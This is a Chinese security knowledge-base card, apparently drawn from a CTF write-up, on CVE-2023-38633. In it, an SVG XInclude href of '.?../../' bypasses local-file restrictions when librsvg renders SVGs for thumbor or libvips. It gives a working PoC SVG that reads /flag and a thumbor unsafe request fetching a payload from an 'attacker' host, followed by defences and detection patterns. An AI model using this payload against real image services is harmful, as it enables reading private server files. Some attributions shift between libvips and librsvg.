---
id: web-generic-xxe-libvips-svg-xinclude-dot-query-parser-differential
title: libvips/thumbor 处理 SVG 时 XInclude href=".?../../" 的 URL 解析器分歧：绕过路径限制读任意本地文件（CVE-2023-38633）
type: scenario
domain: web
path: web/generic/xxe
technique: libvips-svg-xinclude-dot-query-parser-differential-file-read
tags:
- web
- xxe
- xinclude
- svg
- libvips
- thumbor
- file-read
- parser-differential
cve:
- CVE-2023-38633
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1032
  verified_at: '2026-12-10T07:40:41+08:00'
  notes: 已对照原文 thumbor 2 与图16/17/18核对：Dockerfile 为原题环境，thumbor unsafe 直接加载外部 URL 失败（图16），改用 librsvg 的 XInclude：SVG 内 xi:include href=".?../../../../../../../../flag" parse="text" 带 xi:fallback，托管 2.svg 后渲染回显 flag，与卡片 PoC 一致；原文未给组件版本。核对时已修正 CVE 归因：CVE-2023-38633 属 librsvg（libvips/thumbor 经 librsvg 渲染 SVG 时继承该缺陷，修复应升级 librsvg），原卡写为 libvips 的 CVE 已改为 librsvg 并同步修正防御段。dedup_review 成立：与 web-generic-xxe-xinclude-file-read-hidden-surface（可控 XML 值注入 xi:include file:// 直读，无 ? 解析分歧）及 svg-upload XXE 卡不同链。未验证点：未启动 thumbor 复现；原文所引 Canva 博客无法联网复核，CVE 归因按公开信息修正。无 sources/source_url。
url: /docs/web/generic/xxe/web-generic-xxe-libvips-svg-xinclude-dot-query-parser-differential/
draft: false
kb_aliases:
- CVE-2023-38633
- thumbor SVG 任意文件读取
- XInclude 路径穿越
- URL 解析器分歧
- href=".?../../"
- libvips XInclude
- xi:fallback 文件读
---

## 一句话结论

当图片代理/缩略图服务（如 thumbor）用 libvips 渲染用户提供的 SVG、且 libvips 的 SVG 加载器启用 XInclude 时，把 `xi:include` 的 `href` 写成 `.?../../../../etc/passwd`：libvips 的 URI 拼接器把 `.?` 当作当前文档路径的一部分处理，而文件加载/路径校验用的是另一套解析逻辑，两者分歧使相对路径穿越绕过"禁止读本地文件"的限制，把任意文件内容以文本插入 SVG 并随渲染结果回显（CVE-2023-38633）。

## 原理

- thumbor 的 `unsafe` 模式允许把任意 URL 交给图片处理管线；请求的 SVG 被 libvips（librsvg/svgload 路径）解析时，XML 中的 `<xi:include href="..." parse="text">` 会触发 XInclude 子文档加载。
- 正常的 XInclude `href="file:///etc/passwd"` 会被 libvips 的 URL/路径安全策略拒绝；`href=".?../../../../flag"` 则利用 **URL 解析器与文件加载器对同一字符串的不同解释**：URI 解析把 `.?../../` 归一化/裁剪成"当前目录的相对路径"，而实际打开文件时沿用原始相对路径向上穿越，最终落到目标文件。
- `parse="text"` 让非 XML 内容（flag、/etc/passwd）以纯文本并入 SVG 文档；`<xi:fallback>` 在包含失败时提供兜底文本，便于判断可用性。渲染出的图片/响应中即包含文件内容。
- 该漏洞是 librsvg 的已知 CVE-2023-38633（URL 解析器分歧导致 XInclude 路径穿越）；libvips/thumbor 经 librsvg 渲染 SVG 时即暴露，影响将不可信 SVG 交给该图片处理链的场景（thumbor、图片 CDN、头像/缩略图服务）。
- 同类根因：安全校验用一套 URI 解析/规范化逻辑，而实际文件访问用另一套（或未规范化），`?`/`#`/`.` 段在不同解析器下语义不同。

## 触发条件

- 服务端把用户可控的 SVG 交给 libvips（或基于 libvips 的 thumbor 等）解析渲染；
- 解析启用 XInclude（librsvg 默认支持 `<xi:include>`）；
- 攻击者能控制 SVG 内容（上传或让服务端从外部 URL 拉取 SVG）；
- Web 进程对目标文件有读权限。

## 利用步骤

1. 确认缩略图/图片服务的处理链：thumbor `/unsafe/<url>`（或上传 SVG 后请求缩略图），响应内容随 SVG 文本变化。
2. 构造含 XInclude 的 SVG，`href` 用 `.?../../../../etc/passwd` 探测穿越层数，`parse="text"` + `xi:fallback` 便于观察成功/失败。
3. 把 SVG 托管在攻击者服务器（或上传到目标可访问位置），请求服务端渲染该 SVG。
4. 观察返回图片/响应中是否出现文件内容；调整 `../` 层数指向 `/flag` 等目标文件（原文最终读出 flag）。
5. 若服务端缓存渲染结果，更新同名 SVG 可能不生效，需换文件名/路径。

## PoC

```xml
<?xml version="1.0" encoding="UTF-8" standalone="no"?>
<svg width="1000" height="1000" xmlns:xi="http://www.w3.org/2001/XInclude">
  <rect width="600" height="600" style="fill:rgb(255,255,255);" />
  <text x="10" y="100">
    <xi:include href=".?../../../../../../../../flag" parse="text" encoding="UTF-8">
      <xi:fallback>file not found</xi:fallback>
    </xi:include>
  </text>
</svg>
```

```text
# 触发（thumbor 类服务，unsafe 允许任意外部 URL）
GET /thumbor/unsafe/http://attacker/2.svg
# 渲染结果中 xi:include 位置显示目标文件内容（原文读出 flag{...}）
```

## 变体与关联

- 通用 XInclude 文件读取（可控 XML 值注入 `xi:include file://`）见关联卡；本卡差异点是 libvips 的 `.?` URL 解析器分歧绕过本地文件限制（CVE-2023-38633）。
- 同类"URL 解析器分歧"：Java URL 前缀校验绕过、路径规范化差异、`?`/`#` 在 URI 与文件路径中的不同语义。
- 相关 CVE：ImageMagick CVE-2022-44268（PNG 文本 profile 任意文件读）也是"图片处理链读取本地文件"，但载体与解析环节不同。

## 检测与防御

- 防御：升级 librsvg 至修复版本（并同步使用包含该修复的 libvips/thumbor 发行版）；禁用 SVG 的 XInclude/外部实体（librsvg/XML 解析器关闭 XInclude 与外部资源）；缩略图服务不要允许任意外部 URL（thumbor 关闭 unsafe 或加域名白名单）；对 SVG 做安全解析/静态化。
- 检测：缩略图请求的 SVG 中出现 `xi:include`、`.?../`、`file://`；渲染进程读取 `/etc/passwd`、`/flag` 等敏感路径的文件访问审计。
